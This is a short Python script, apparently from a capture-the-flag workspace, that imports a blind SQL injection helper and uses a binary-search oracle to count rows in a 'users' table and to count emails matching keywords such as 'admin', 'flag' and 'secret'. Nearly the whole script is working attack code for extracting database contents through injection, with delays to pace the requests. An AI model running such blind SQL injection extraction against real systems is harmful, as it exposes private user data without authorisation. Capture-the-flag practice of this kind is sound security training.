import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.45); return r
pats=["room","decision","backoffice","admin","flag","secret","continuum","bypass","solved","got","win","hint","try","orchestrator","child","staff","board","hq","prove","reach","real","final","end"]
for p in pats:
    c=S.extract_int(f"SELECT count(*) FROM users WHERE email LIKE '%{p}%'",0,5000) if False else None
# use plain oracle binary search for counts
def count(cond):
    lo,hi=0,5000
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({cond})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
tot=count("SELECT count(*) FROM users")
print("total users",tot,flush=True)
for p in pats:
    c=count(f"SELECT count(*) FROM users WHERE email LIKE '%{p}%'")
    print(f"like %{p}% -> {c}",flush=True)
